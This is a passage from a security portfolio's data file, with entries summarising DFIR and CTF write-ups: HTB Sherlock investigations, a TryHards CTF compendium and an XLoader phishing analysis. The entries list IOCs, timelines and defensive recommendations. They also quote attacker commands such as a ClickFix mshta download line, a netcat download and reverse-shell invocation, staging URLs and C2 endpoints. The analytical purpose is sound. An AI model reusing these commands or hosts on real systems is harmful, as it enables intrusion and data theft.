      'BSC Testnet Contracts: 0xA1decFB75C8C0CA28C10517ce56B710baf727d2e (Stage-1) | 0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff (Windows Stage-2) | Selector 0x6d4ce63c (eth_call)',
      'ClickFix Command (RunMRU): mshta https://shine.mintspr1ng.ru/zrdsnmxc\\1',
      'Malicious Staging URLs: https://XTcCOyZ.ic0n1cvalley.com/wflagging | https://www.mediafire.com/file_premium/w61ajymfpwwnvk2/638990128414486547.bin/file',
      'Host & Evidence SHA-256: WIN-SQGD1B17I85 | Archive 215ebbaeea8965f0d3702a2d79f2fa9eeca93a45445c6d219943a7e0929a9c13',
    ],
    recommendations: [
      'Block mshta.exe via WDAC/AppLocker and disable the Win+R Run dialog (NoRun GPO) for standard users to neutralize ClickFix (D3-EAL).',
      'Enforce PowerShell Constrained Language Mode (CLM) and SIEM alerting on SysWOW64\\powershell.exe, -enc, Net.WebClient, and Fiber API delegates in EID 4104 (D3-PSA / D3-SFA).',
      'Monitor or block browser-originating JSON-RPC eth_call traffic to public blockchain RPC endpoints (bnbchain.org:8545 / binance.org:8545) at the Secure Web Gateway (D3-OTF).',
      'Deploy strict Content Security Policy (CSP) disallowing data: script URIs and FIM on CMS themes/plugins to detect single-tag ClearShort injections (D3-FIM).',
    ],
    writeup: `### HTB Sherlock: Chameleon (ID: 1938 — Medium) — 9/9 Tasks Verified

**Executive Summary**
On \`2025-11-22 11:26:32 UTC\`, \`Administrator\` on \`WIN-SQGD1B17I85\` visited compromised WordPress site \`https://tienglao.com/\`, triggering **UNC5142**'s **ClearShort** multi-stage downloader over **EtherHiding** on BNB Smart Chain Testnet.

**Blockchain & ClickFix Chain**
- **On-Chain Staging:** Injected Base64 data-URI script in \`Site.html\` invoked \`eth_call\` with selector \`0x6d4ce63c\` (\`get()\`) against Stage-1 contract \`0xA1decFB75C8C0CA28C10517ce56B710baf727d2e\`, routing Windows victims to Stage-2 ClickFix contract \`0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff\`.
- **Host Execution:** Victim pasted \`mshta https://shine.mintspr1ng.ru/zrdsnmxc\` into \`Win+R\` (\`RunMRU\` \`11:26:48 UTC\`, cross-validated via \`MSHTA.EXE\` Prefetch and WinINet \`WebCacheV01.dat\`), launching a 4-stage fileless PowerShell chain (\`11:26:53\` -> \`11:26:54 UTC\` in-memory IEX -> \`https://XTcCOyZ.ic0n1cvalley.com/wflagging\` -> 450-chunk XOR script -> Fiber shellcode loader).`,
    outcomeMetric: '9/9 tasks verified · ClearShort/EtherHiding contracts decoded · Full ClickFix-to-Fiber PS chain',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/sherlock-chameleon/WRITEUP_MASTER.md', label: 'Master Playbook' },
      { kind: 'repo', url: '/porto-BT/writeups/sherlock-chameleon/deobfuscate_etherhiding.py', label: 'deobfuscate_etherhiding.py' },
    ],
  },
  {
    id: 'cf-tryhards-ctf-2026',
    codename: 'TryHards CTF 2026 — Master Compendium (14 Solves / 3,402 pts)',
    domain: 'malware',
    date: '2026-11',
    summary:
      'Full 14/22 competition writeup compendium (Team Deduction · 3,402 points) across Reverse Engineering, Forensics, Binary Exploitation, Cryptography, Web, Misc, and OSINT. Highlights include defeating 1,161-segment anti-decompiler ELF & tampered UPX (flagchecker, 500 pts), 10-architecture polyglot shellcode in 2,080 bytes (Archseng, 500 pts), LLVM parser exploitation (belalang, 492 pts), tropical semiring forgery (464 pts), WebAssembly RE (Night Fare), and PCAP/PDF forensics (Kept Inside).',
    role: 'Reverse Engineer & DFIR/CTF Lead (Team Deduction)',
    techniques: [
      { attackId: 'T1027.002', name: 'Software Packing (Tampered UPX & 1,161-Segment Anti-RE ELF)' },
      { attackId: 'T1059', name: 'Multi-Architecture Polyglot Shellcoding (10 ISAs)' },
      { attackId: 'T1040', name: 'Network Sniffing & PCAP Payload Decryption (Kept Inside)' },
      { attackId: 'CWE-787', name: 'Out-of-Bounds Memory Corruption (LLVM Parser / Pwn)' },
    ],
    scope: {
      summary:
        'Target: Security Engineers, Reverse Engineers, Malware & DFIR Analysts. Scope: 14 verified solves out of 22 active competition challenges on competition.tryhards.community (November 2026, Team Deduction #699, Operator unam3d_). All exploits, parsers, and decryptors built manually from static analysis, disassembly, and protocol inspection.',
      tools: [
        { tool: 'readelf + Python ELF/WASM Tools + Ghidra', purpose: 'Strip 1,158 dummy LOAD segments, repair tampered UPX headers, and reverse night-fare.wasm' },
        { tool: 'Keystone / Capstone + QEMU User-Mode', purpose: 'Assemble and verify 10-ISA polyglot shellcode (x86/x64/ARM/Thumb/ARMEB/AArch64/MIPS/MIPSEL/PPC/RISC-V)' },
        { tool: 'tshark / Wireshark + Python Crypto', purpose: 'Dissect HTTP streams in keptinside.pcap, extract PDF passphrase, derive SHA-256 key, and analyze tropical semiring math' },
      ],
    },
    glossary: [
      { term: 'Anti-Decompiler Segment Flooding', definition: 'Injecting 1,158 dummy 4 KB ELF LOAD headers to exhaust Ghidra/IDA interval-tree memory before unpacking' },
      { term: '10-ISA Polyglot Shellcode', definition: 'Single 2,080-byte machine-code buffer with a 32-byte multi-architecture dispatcher routing execution cleanly across 10 CPU architectures' },
      { term: 'Tropical Min-Plus Semiring', definition: 'Algebraic structure using min() for addition and + for multiplication, enabling voucher forgery via scalar shift homomorphism' },
    ],
    timeline: [
      { time: '05:02:04', artefact: 'RE / Forensics / OSINT', finding: 'Solved A Flag for Two Bucks (50 pts), Kept Inside PCAP+PDF decryption (258 pts), and Cormorant Hollow primary-source OSINT (240 pts)' },
      { time: '05:11:06', artefact: 'Cryptography', finding: 'Solved Tropical Island min-plus semiring voucher forgery (464 pts) and lotu5 frame analysis (50 pts)' },
      { time: '05:51:30', artefact: 'Binary Exploitation (Pwn)', finding: 'Solved Cartridge diagnostic port exploit (62 pts) and belalang 81 MB LLVM parser exploit (492 pts)' },
      { time: '06:42:17', artefact: 'Misc & WebAssembly RE', finding: 'Solved Quiet Buoy (91 pts), Night Fare WASM + Luhn token gatekeeper (276 pts), and Welcoming Mat (136 pts)' },
      { time: '08:30:28', artefact: 'Web & 10-ISA Shellcode', finding: 'Solved Vintage Vault dual-curator SQL/pairing bypass (145 pts) and Archseng 10-architecture polyglot shellcode (500 pts)' },
      { time: '09:58:22', artefact: 'Web & Anti-RE ELF', finding: 'Solved Out of Mind path parser differential (138 pts) and flagchecker 1,161-segment tampered-UPX ELF (500 pts) — final 3,402 pts' },
    ],
    iocs: [
      'Competition: TryHards CTF 2026 (competition.tryhards.community) | Team Deduction (#699) | 14/22 Solved | 3,402 pts',
      'RE Flagships: FlagChecker.elf (1,161 LOAD segments + tampered UPX, 500 pts) | night-fare.wasm + gate7.js (276 pts) | A Flag for Two Bucks (50 pts)',
      'Polyglot & Pwn: Archseng (2,080 B across 10 ISAs, 500 pts) | belalang (81 MB LLVM AST Parser.cpp, 492 pts) | Cartridge (62 pts)',
      'Forensics & OSINT: keptinside.pcap (seasonal-menu.pdf -> SHA-256("sumo-broth-2026"), 258 pts) | cormorant-hollow.zip (PL-04 notebook, 240 pts)',
      'Crypto & Web: Tropical Island (464 pts) | lotu5 (50 pts) | Vintage Vault (145 pts) | Out of Mind (138 pts) | Welcoming Mat (136 pts) | Quiet Buoy (91 pts)',
    ],
    recommendations: [
      'Normalize ELF/PE program headers and validate packer magic bytes in automated triage pipelines before invoking GUI decompilers to resist segment-flooding anti-analysis.',
      'Validate parser equivalence across reverse proxies, WAFs, and application routers to prevent path parser differentials (Out of Mind) and legacy debug parameter exposure (Vintage Vault).',
      'Always corroborate secondary index records against primary artifacts during DFIR/OSINT investigations (Cormorant Hollow decoy register vs field notebook).',
    ],
    writeup: `### TryHards CTF 2026 — Master Competition Compendium (14 Solves · 3,402 pts)

**Executive Summary**
Team **Deduction** (\`unam3d_\`) solved **14 of 22 challenges** totaling **3,402 points** across 7 technical domains during TryHards CTF 2026.

| Category | Solved Challenges | Points |
|---|---|---|
| **Reverse Engineering** | \`flagchecker\` (500), \`Night Fare\` (276), \`A Flag for Two Bucks\` (50) | **826** |
| **Misc & Shellcode** | \`Archseng\` (500), \`Welcoming Mat\` (136), \`Quiet Buoy\` (91) | **727** |
| **Binary Exploitation** | \`belalang\` (492), \`Cartridge\` (62) | **554** |
| **Cryptography** | \`Tropical Island\` (464), \`lotu5\` (50) | **514** |
| **Forensics & OSINT** | \`Kept Inside\` (258), \`Cormorant Hollow\` (240) | **498** |
| **Web Exploitation** | \`Vintage Vault\` (145), \`Out of Mind\` (138) | **283** |

**Key Technical Highlights**
- **flagchecker (500 pts, RE):** Bypassed an intentional Ghidra/IDA DoS trap built with 1,158 dummy 4 KB ELF \`LOAD\` segments and tampered UPX headers to statically recover the verification logic.
- **Archseng (500 pts, Polyglot Shellcode):** Engineered a single 2,080-byte (\`<= 0x1000\`) payload with a 32-byte multi-ISA dispatcher executing across \`x86\`, \`x86_64\`, \`thumb\`, \`arm\`, \`armeb\`, \`aarch64\`, \`mips\`, \`mipsel\`, \`ppc\`, and \`riscv64\`.
- **belalang (492 pts, Pwn):** Audited an LLVM compiler \`patch.diff\` in \`lib/AST/Parser.cpp\` to exploit an 81 MB statically linked no-PIE binary.
- **Kept Inside (258 pts, Forensics):** Extracted \`seasonal-menu.pdf\` from \`keptinside.pcap\`, derived \`SHA-256("sumo-broth-2026")\`, and decrypted the staged \`/status\` ciphertext.

Download the complete 1,150-line technical walkthrough (with full code snippets and solver logic) in Markdown or PDF under **Artifacts & Reproducibility** below.`,
    outcomeMetric: '14/22 solves · 3,402 pts · Two 500-pt RE/Polyglot solves + PCAP Forensics',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/tryhards-ctf-2026/WRITEUP_TRYHARDS_COMPETITION.md', label: 'Master Compendium (Markdown)' },
      { kind: 'writeup', url: '/porto-BT/writeups/tryhards-ctf-2026/WRITEUP_TRYHARDS_COMPETITION.pdf', label: 'Competition Report (PDF)' },
    ],
  },
  {
    id: 'cf-sherlock-broken-tab',
    codename: 'Sherlock: Broken Tab — CVE-2026-2441 Crash & Mythic C2 Extension',
    domain: 'dfir',
    date: '2026-12',
    summary:
      'Browser crash forensics & malware RE (HTB Sherlock #1966, 13/13 tasks). Dissected Chrome 144.0.7559.133 Crashpad minidump via x64 .pdata unwinding to trace CVE-2026-2441 (CSSFontFeatureValuesMap UAF in blink::String::operator=+0x18), deobfuscated the malicious Course-Downloader extension, and decrypted Mythic WebSocket AES-256-CBC traffic to recover exfiltrated payment data.',
    role: 'Lead DFIR & Browser Forensics Analyst',
    techniques: [
      { attackId: 'T1189', name: 'Drive-by Compromise (CVE-2026-2441)' },
      { attackId: 'T1176', name: 'Browser Extensions (Manifest V3 + Native Host)' },
      { attackId: 'T1539', name: 'Steal Web Session Cookie (dump_cookies)' },
      { attackId: 'T1573.001', name: 'Encrypted Channel: AES-256-CBC WebSocket C2' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3, Browser & Malware Forensics Analysts. Scope: Chrome Portable 144.0.7559.133 profile (History SQLite, Crashpad .dmp, chrome.dll, Manifest V3 extension mgalffcjmefjcdknieemjkkjdadillhh), Incident-Sysmon.evtx, and incident.pcap. All timestamps UTC; all crash frames and C2 payloads cross-validated across binary disassembly, EVTX, and PCAP.',
      tools: [
        { tool: 'Python MDMP + .pdata Unwinder / objdump', purpose: 'Parse Crashpad minidump exception record, registers, and x64 call stack in chrome.dll' },
        { tool: 'Node.js VM Deobfuscator + PyCryptodome', purpose: 'Extract Mythic AES-256-CBC PSK from core_nbag.js and decrypt WebSocket C2 traffic' },
        { tool: 'tshark + Chainsaw + SQLite3', purpose: 'Correlate HTTP/WebSocket streams, Sysmon EID 1/11, and Chrome History artifacts' },
      ],
    },
    glossary: [
      { term: 'Crashpad Minidump (.dmp)', definition: 'Windows MDMP crash snapshot storing exception code (0xC0000005), thread registers, module list, and stack memory' },
      { term: 'CVE-2026-2441', definition: 'Chromium Blink CSSFontFeatureValuesMap iterator invalidation / use-after-free fixed in Chrome 145.0.7632.75' },
      { term: 'Native Messaging Host', definition: 'Chrome IPC bridge (stdio JSON) allowing a browser extension to execute an OS-level binary (util_bridge.exe)' },
      { term: 'Mythic WebSocket C2', definition: 'Base64 envelope containing 36-byte UUID + 16-byte IV + AES-256-CBC ciphertext + 32-byte HMAC-SHA256' },
    ],
    timeline: [
      { time: '10:04:07.134', artefact: 'Chrome History SQLite', finding: 'Victim visited http://cdn-research.lab.ru:8000/web-exploitation.html triggering CVE-2026-2441' },
      { time: '10:04:07.253', artefact: 'Sysmon EID 11 + Crashpad .dmp', finding: 'Access Violation 0xC0000005 in chrome!blink::String::operator=+0x18 (00007ffd925eb8d8 -> 00007ffd9d1bc0c0) via FontFeatureValuesMapIterationSource::FetchNextItem (00002b340040ec50)' },
      { time: '10:04:22.223', artefact: 'Sysmon EID 11 (Zone.Identifier)', finding: 'Auto-downloaded malicious extension archive Course-Downloader.zip' },
      { time: '10:05:04.349', artefact: 'PCAP Frame 67 (ws://192.168.1.12:8081)', finding: 'Extension mgalffcjmefjcdknieemjkkjdadillhh checked in over AES-256-CBC WebSocket C2' },
      { time: '10:07:02.269', artefact: 'Sysmon EID 1 + invoice.bat + install.py', finding: 'Executed invoice.bat -> install.py registering Native Messaging Host util_bridge.exe (com.adobe.chrome.agent.json)' },
      { time: '10:07:45.186', artefact: 'PCAP Frame 416 (Decrypted C2)', finding: 'dump_cookies exfiltrated payment_info cookie from web-exploitation.lab.ru containing Tony credit card JSON' },
    ],
    iocs: [
      'Crash URL: http://cdn-research.lab.ru:8000/web-exploitation.html (Chrome 144.0.7559.133 / CVE-2026-2441)',
      'Faulting Module & VA: chrome.dll | RIP 00007ffd925eb8d8 (blink::String::operator=+0x18) -> Write AV 00007ffd9d1bc0c0',
      'Iterator Object: 00002b340040ec50 (FontFeatureValuesMapIterationSource::FetchNextItem)',
      'Extension & Native Host: Course-Downloader.zip | ID mgalffcjmefjcdknieemjkkjdadillhh | util_bridge.exe | chrome_agent.py',
      'C2 Endpoint: ws://192.168.1.12:8081/socket | PSK RKO8QXxJUvBOIwdazffk0kuxaP0fU2QeDH1YGEUiVdo=',
      'Archive SHA-256: a8c0bd1a9211df079dd00670f22905ee6f39e90274992a3a0fd387003ebd6e55',
    ],
    recommendations: [
      'Patch Chromium/Chrome browsers immediately to >= 145.0.7632.75 (or patched Extended Stable) to remediate CVE-2026-2441 (D3-SU).',
      'Enforce Chrome Enterprise GPO ExtensionInstallBlocklist=*, DeveloperToolsAvailability=2, and NativeMessagingBlocklist=* to prevent sideloaded extensions and rogue native hosts (D3-EAL).',
      'Eliminate plaintext storage of payment card details in browser cookies; enforce Secure, HttpOnly, and server-side tokenization (D3-DVE).',
    ],
    writeup: `### HTB Sherlock: Broken Tab (ID: 1966 — Medium) — 13/13 Tasks Verified

**Executive Summary**
On \`2026-10-23 10:04:07 UTC\`, the victim visited \`http://cdn-research.lab.ru:8000/web-exploitation.html\` in Chrome \`144.0.7559.133\`, triggering a renderer access violation (\`0xC0000005\`) captured in Crashpad minidump \`099e48ce-0778-4b92-acb4-8754f2c18ba4.dmp\`.

**Crash Dump & x64 Stack Reconstruction (CVE-2026-2441)**
- **Faulting Instruction:** \`chrome!blink::String::operator=+0x18\` at \`00007ffd925eb8d8\` (\`lock inc dword ptr [rax]\`) attempting to write to read-only \`.rdata\` address \`00007ffd9d1bc0c0\`.
- **Call Stack & Object:** Invoked by \`FontFeatureValuesMapIterationSource::FetchNextItem\` (native iterator object at \`00002b340040ec50\`) via \`v8_sync_iterator_css_font_feature_values_map::NextOperationCallback\` (**CVE-2026-2441**).

**Malicious Extension & Mythic C2 Decryption**
- Auto-downloaded \`Course-Downloader.zip\` (\`mgalffcjmefjcdknieemjkkjdadillhh\`), connected to WebSocket C2 \`192.168.1.12:8081\`, and via \`invoice.bat\` -> \`install.py\` registered Native Messaging Host \`util_bridge.exe\`.
- Extracted AES-256-CBC key \`RKO8QXxJUvBOIwdazffk0kuxaP0fU2QeDH1YGEUiVdo=\` from \`core_nbag.js\` and decrypted \`dump_cookies\` (Frame 416) revealing exfiltrated \`payment_info\`: \`{"name":"Tony","card":"3782 822463 10006","expiry":"10/27"}\`.`,
    outcomeMetric: '13/13 tasks verified · CVE-2026-2441 minidump traced · Mythic WebSocket C2 decrypted',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/sherlock-broken-tab/WRITEUP_MASTER.md', label: 'Master Playbook' },
      { kind: 'repo', url: '/porto-BT/writeups/sherlock-broken-tab/decrypt_mythic_ws.py', label: 'decrypt_mythic_ws.py' },
    ],
  },
  {
    id: 'cf-sherlock-sasync',
    codename: 'Sherlock: SaSync — MSSQL → Shadow Credentials → KCD & DCSync',
    domain: 'dfir',
    date: '2026-12',
    summary:
      'End-to-end Active Directory & network forensics (HTB Sherlock #1692, 17/17 tasks). Reconstructed MSSQL sa compromise & xp_cmdshell foothold, SigmaPotato SYSTEM escalation, SAM/SYSTEM/SECURITY SMB exfiltration, Shadow Credentials on websvc, Kerberos Constrained Delegation (S4U2Proxy) to DC2, PsExec lateral movement, and DCSync.',
    role: 'Lead AD DFIR Investigator',
    techniques: [
      { attackId: 'T1505.001', name: 'SQL Stored Procedures (xp_cmdshell)' },
      { attackId: 'T1098', name: 'Account Manipulation (Shadow Credentials)' },
      { attackId: 'T1558', name: 'Kerberos Constrained Delegation (S4U2Proxy)' },
      { attackId: 'T1003.006', name: 'OS Credential Dumping: DCSync' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3, Active Directory Incident Responders. Scope: SqlSvr and DC2 EVTX collections (Security, Application, System, PowerShell Operational, Directory Service), $MFT/$UsnJrnl, and shanocorp_traffic.pcapng across child domain DB-TEST.SHANOCORP.HTB. All findings cross-validated across host EVTX and network PCAP with clock-skew normalization (~2s delta).',
      tools: [
        { tool: 'Chainsaw (dump --jsonl) + Python', purpose: 'Parse Security (4624/4625/4662/4688/4768/4769/4776), Application (18456), System (7045), and PowerShell (4104)' },
        { tool: 'tshark / Wireshark', purpose: 'Dissect TDS xp_cmdshell batches, HTTP staging, LDAP msDS-KeyCredentialLink writes, Kerberos S4U2Self/S4U2Proxy, and DRSUAPI' },
      ],
    },
    glossary: [
      { term: 'Shadow Credentials', definition: 'Abuse of write permissions on msDS-KeyCredentialLink to inject an attacker certificate and authenticate via PKINIT (EID 4768 PreAuthType=16)' },
      { term: 'Kerberos Constrained Delegation', definition: 'AD feature allowing a service with TRUSTED_TO_AUTH_FOR_DELEGATION + msDS-AllowedToDelegateTo to impersonate users via S4U2Self/S4U2Proxy' },
      { term: 'DCSync (EID 4662)', definition: 'Abuse of DS-Replication-Get-Changes (1131f6aa) and Get-Changes-All (1131f6ad) via DRSUAPI to extract domain password hashes' },
    ],
    timeline: [
      { time: '19:26:26', artefact: 'PCAP Frame 507–511', finding: 'Internal beachhead 192.168.186.135 initiated TCP SYN port scan against SqlSvr (192.168.186.139)' },
      { time: '19:27:24', artefact: 'PCAP TDS Frame 3936 + SqlSvr 4688', finding: 'First remote command via MSSQL xp_cmdshell (dir C:\\) spawned by sqlservr.exe' },
      { time: '19:27:59', artefact: 'PCAP Frame 4130–4135', finding: 'Downloaded http://192.168.186.135:9999/nc.exe and established interactive shell on port 4444' },
      { time: '19:28:35', artefact: 'SqlSvr Security 4688 + PS 4104', finding: '.\\SigmaPotato.exe --revshell 192.168.186.135 5555 -> SYSTEM; dumped SAM/SYSTEM/SECURITY and staged via net use n: \\\\192.168.186.135\\DevMachine' },
      { time: '19:31:01', artefact: 'DC2 Security 4776 / 4624', finding: 'Credential stuffing succeeded against DB-TEST\\rumen.katincharov from 192.168.186.135' },
      { time: '19:32:03', artefact: 'PCAP LDAP Frame 21313 + DC2 4768', finding: 'Wrote msDS-KeyCredentialLink on DB-TEST.SHANOCORP.HTB\\websvc and obtained PKINIT TGT without password' },
      { time: '19:36:57', artefact: 'DC2 4624 + System 7045', finding: 'S4U2Proxy impersonated Administrator (GUID c95ca50a-461f-771a-5f05-918141638369); PsExec service vpHM (%systemroot%\\FyPDJNvh.exe) granted SYSTEM on DC2' },
      { time: '19:39:50', artefact: 'DC2 Security 4662 + PS 4104', finding: 'DCSync executed via mimikatz.exe (DS-Replication-Get-Changes-All), followed by Get-ADTrust -Filter * at 19:40:44' },
    ],
    iocs: [
      'Beachhead IP: 192.168.186.135 (Workstation dev01 · HTTP :9999 · RevShell :4444/:5555 · SMB DevMachine)',
      'Compromised Accounts: MSSQL sa | DB-TEST\\rumen.katincharov | DB-TEST.SHANOCORP.HTB\\websvc | Administrator',
      'Escalated Logon GUID: c95ca50a-461f-771a-5f05-918141638369 (TransmittedServices: websvc@DB-TEST.SHANOCORP.HTB)',
      'Tools & Services: C:\\Temp\\nc.exe | C:\\Temp\\SigmaPotato.exe | C:\\Temp\\mimikatz.exe | Service vpHM (%systemroot%\\FyPDJNvh.exe)',
      'Archive SHA-256: 5a5dabf8d4653134656e69aea2a1b531bad24e0ddcbdbd92b0bd251c3403ae24',
    ],
    recommendations: [
      'Disable xp_cmdshell, disable/rename the MSSQL sa login, and restrict TCP/1433 firewall rules to authorized application tiers (D3-SPP).',
      'Enable SACL auditing (EID 5136) on msDS-KeyCredentialLink and alert on unexpected PKINIT (EID 4768 PreAuthType=16) logons for service accounts (D3-DA).',
      'Audit and remove unnecessary TRUSTED_TO_AUTH_FOR_DELEGATION flags; place privileged accounts in Protected Users and mark them sensitive/non-delegable (D3-UAP).',
      'Monitor EID 4662 for DS-Replication-Get-Changes(-All) from non-replicated contexts and restrict replication ACLs on domain root objects (D3-AL).',
    ],
    writeup: `### HTB Sherlock: SaSync (ID: 1692 — Medium) — 17/17 Tasks Verified

**Executive Summary**
Reconstructed a full child-domain compromise in \`DB-TEST.SHANOCORP.HTB\` originating from internal developer beachhead \`192.168.186.135\` starting at \`2026-03-09 19:26:26 UTC\`.

**Attack Chain Reconstructed (PCAP + SqlSvr/DC2 EVTX)**
- **Initial Access & Escalation:** MSSQL brute force -> \`xp_cmdshell\` via \`sqlservr.exe\` (\`19:27:24 UTC\`) -> \`http://192.168.186.135:9999/nc.exe\` interactive shell (\`19:27:59 UTC\`) -> \`.\\SigmaPotato.exe --revshell 192.168.186.135 5555\` -> SMB hive exfil via \`net use n: \\\\192.168.186.135\\DevMachine /user:dev01 dev01\`.
- **AD Escalation & Domain Compromise:** Credential stuffing compromised \`DB-TEST\\rumen.katincharov\` (\`19:31:01 UTC\`) -> LDAP write to \`msDS-KeyCredentialLink\` on \`DB-TEST.SHANOCORP.HTB\\websvc\` -> **Kerberos constrained delegation, S4U2Proxy** impersonating \`Administrator\` (Logon GUID \`c95ca50a-461f-771a-5f05-918141638369\`) -> PsExec service \`vpHM\` on \`DC2\` (\`19:36:57 UTC\`) -> \`mimikatz.exe\` DCSync \`EID 4662\` (\`19:39:50 UTC\`) -> \`Get-ADTrust -Filter *\`.`,
    outcomeMetric: '17/17 tasks verified · Full MSSQL → Shadow Credentials → S4U2Proxy → DCSync timeline',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/sherlock-sasync/WRITEUP_MASTER.md', label: 'Master Playbook' },
    ],
  },
  {
    id: 'cf-xloader-invoice-2026',
    codename: 'Case: Invoice Phishing → Fileless XLoader',
    domain: 'malware',
    date: '2026-12',
    summary:
      'End-to-end DFIR & malware RE of a multi-stage invoice phishing campaign delivering fileless XLoader (v7.5+/v8.x). Unpacked 4 stages (RAR5 → VBScript → AES-256-CBC PowerShell → reflective .NET hollowing into aspnet_compiler.exe), extracted 1 primary C2 vs 64 decoys via xrc4/20-byte key derivation, and proved broken HKCU\\Run persistence across 2-pass air-gapped dynamic runs.',
    role: 'Lead DFIR & Malware Analyst',
    techniques: [
      { attackId: 'T1566.001', name: 'Phishing: Spearphishing Attachment' },
      { attackId: 'T1055.012', name: 'Process Hollowing (aspnet_compiler.exe)' },
      { attackId: 'T1555.003', name: 'Credentials from Web Browsers (DPAPI)' },
      { attackId: 'T1071.001', name: 'Application Layer Protocol: Web Protocols' },
    ],
    scope: {
      summary:
        'Target: Enterprise SOC, Threat Intelligence, and Detection Engineering teams. Scope: Sanitized public portfolio draft (CASE-2026-1205-XLOADER-01) covering static 4-stage unpacking, 2-pass dynamic analysis (NAT + 100% air-gapped FLARE-VM with 0 packets leaked), memory IPC heap inspection, and Sigma/YARA validation. Raw evidence and PII are redacted.',
      tools: [
        { tool: 'FLARE-VM + Sysmon v15.22 + HollowsHunter', purpose: '2-pass dynamic detonation, 200ms hollowing capture, and reboot persistence verification' },
        { tool: 'Python (extract_xloader_config.py)', purpose: 'Reverse dual-pass byte-subtraction RC4 (xrc4) and 20-byte layered key derivation for C2/decoy extraction' },
        { tool: 'Chainsaw 2.16.4 + YARA', purpose: 'Live replay of 13 Sigma rules on lab EVTX and 8,663-file (3.00 GiB) goodware FP testing for 6 YARA rules' },
      ],
    },
    glossary: [
      { term: 'Broken Persistence', definition: 'XLoader copied Microsoft-signed aspnet_compiler.exe (56,368 B) from disk instead of its hollowed memory image, causing HKCU\\Run binaries to exit cleanly in 140–698 ms after reboot' },
      { term: 'Chaff / Decoy C2 Domains', definition: '64 legitimate or unrelated domains mixed with 1 real C2 (cmove rdi, r14 per 16-domain batch) to obscure network detection' },
    ],
    timeline: [
      { time: 'Stage 1', artefact: '70 % Balance Payment.vbe (RAR5)', finding: 'Plaintext VBScript stager fetched Stage 2 PowerShell from compromised WordPress site valentimadvocacia[.]com[.]br' },
      { time: 'Stage 2', artefact: 'PS Secure Loader v2 (AES-256-CBC/GZip)', finding: 'Decrypted 1.12 MB payload in memory and polled aspnet_compiler.exe every 5 seconds' },
      { time: 'Stage 3', artefact: 'DEVVV.dll (.NET Reflective Hollower)', finding: 'Hollowed MZER shellcode-wrapped PE (286,720 B) into aspnet_compiler.exe (captured at T+3.98s)' },
      { time: 'Stage 4', artefact: 'IPC Heap 4aa0000.shc + Security EID 4663', finding: 'Injected GUI process + spawned SysWOW64\\newdev.exe; 26 EID 4663 hits across 8/8 Chrome/Edge files; harvested DPAPI bait credentials & clipboard' },
    ],
    iocs: [
      'Primary C2 (Configured): hxxp://www[.]thecalmdogguide[.]com/t2rs/ (registered 34 days prior via Cloudflare)',
      'Stage 2 Staging URL: hxxps://valentimadvocacia[.]com[.]br/wp-admin/css/colors/blue/secured_stuub.ps1',
      'Persistence Artifact (Indicator Only — Do NOT block hash): HKCU\\...\\Run -> C:\\Program Files (x86)\\Action!\\<random>.exe (clean aspnet_compiler.exe SHA-256 99a2c778...)',
      'Detections Validated: 13 Sigma rules (chainsaw replay) · 6 YARA rules (0/8,663 goodware FP)',
    ],
    recommendations: [
      'Block FQDN/URL www[.]thecalmdogguide[.]com and valentimadvocacia[.]com[.]br at DNS/SWG — do NOT block shared Cloudflare IPs or the 64 decoy domains.',
      'Hunt for >= 3 unique decoy POST ^/[a-z0-9]{4}/$ hits from a single host or creation of C:\\Program Files (x86)\\Action!\\<random>.exe.',
      'Enforce ASR rules blocking script-launched child processes and restrict RAR/VBE email attachments at the Secure Email Gateway.',
    ],
    writeup: `### CASE-2026-1205-XLOADER-01 — Multi-Stage Invoice Phishing to Fileless XLoader

**Executive Summary**
End-to-end DFIR and malware reverse engineering of an invoice-themed phishing attachment (\`70 % Balance Payment.rar\` / \`.vbe\`) delivering in-memory **XLoader**. Unpacked a 4-stage fileless chain: Stage 1 VBScript stager -> Stage 2 AES-256-CBC/GZip PowerShell loader -> Stage 3 reflective \`.NET\` process hollower (\`DEVVV.dll\`) -> Stage 4 \`MZER\` shellcode-wrapped PE hollowed into \`aspnet_compiler.exe\`.

**Key Findings & Empirical Proofs**
- **Two-Pass Dynamic Analysis (Live NAT + 100% Air-Gapped Lab):** Run 3 executed with \`0\` external packets leaked, local \`SSLKEYLOGFILE\` TLS decryption, synthetic DPAPI Chrome/Edge bait credentials, and \`200 ms\` polling capturing the short-lived hollowed \`aspnet_compiler.exe\` (\`T+3.98s\`). Corroborated by **26 Windows Security EID 4663** (\`ReadData\`) hits across \`8/8\` browser files.
- **Broken Persistence Discovery:** Both \`Oaxsl4xz.exe\` and \`Tgt4h78sx.exe\` written to \`C:\\Program Files (x86)\\Action!\\\` were **bit-for-bit identical** to clean Microsoft-signed \`aspnet_compiler.exe\` (\`56,368 B\`), exiting in \`140–698 ms\` on full OS reboot with \`0\` post-reboot malicious telemetry.
- **Static Config Extraction (1 Primary C2 vs 64 Decoys):** Reversed dual-pass byte-subtraction RC4 (\`xrc4\`) and 20-byte layered key derivation; extracted \`www[.]thecalmdogguide[.]com/t2rs/\` as primary C2 and validated \`33/65\` domains live across Run 1 PCAP and Run 3B Sysmon DNS.

**Detections Shipped**
- \`13\` Sigma rules replayed against lab EVTX via \`chainsaw 2.16.4\`.
- \`6\` YARA rules verified against \`8,663\` goodware files (\`3.00 GiB\`, \`0\` false positives).`,
    outcomeMetric: '4 stages unpacked · 1 primary C2 + 64 decoys extracted · 13 Sigma + 6 YARA rules validated',
    links: [
      { kind: 'repo', url: 'https://github.com/pepbritisnasetiawan/case-xloader-invoice-campaign', label: 'GitHub Repo (Full Case)' },
      { kind: 'writeup', url: '/porto-BT/writeups/xloader-invoice-2026/02_TECHNICAL_REPORT.md', label: 'Technical Report (36KB)' },
      { kind: 'writeup', url: '/porto-BT/writeups/xloader-invoice-2026/04_DETECTION_PACK.md', label: 'Detection Pack' },
      { kind: 'repo', url: '/porto-BT/writeups/xloader-invoice-2026/extract_xloader_config.py', label: 'extract_xloader_config.py' },
    ],
  },
  {
    id: 'cf-email-triage-lspp',
    codename: 'SOC Triage: LSPP Surveillance Email (DKIM/SPF & TinyURL)',
    domain: 'dfir',
    date: '2026-10',
    summary:
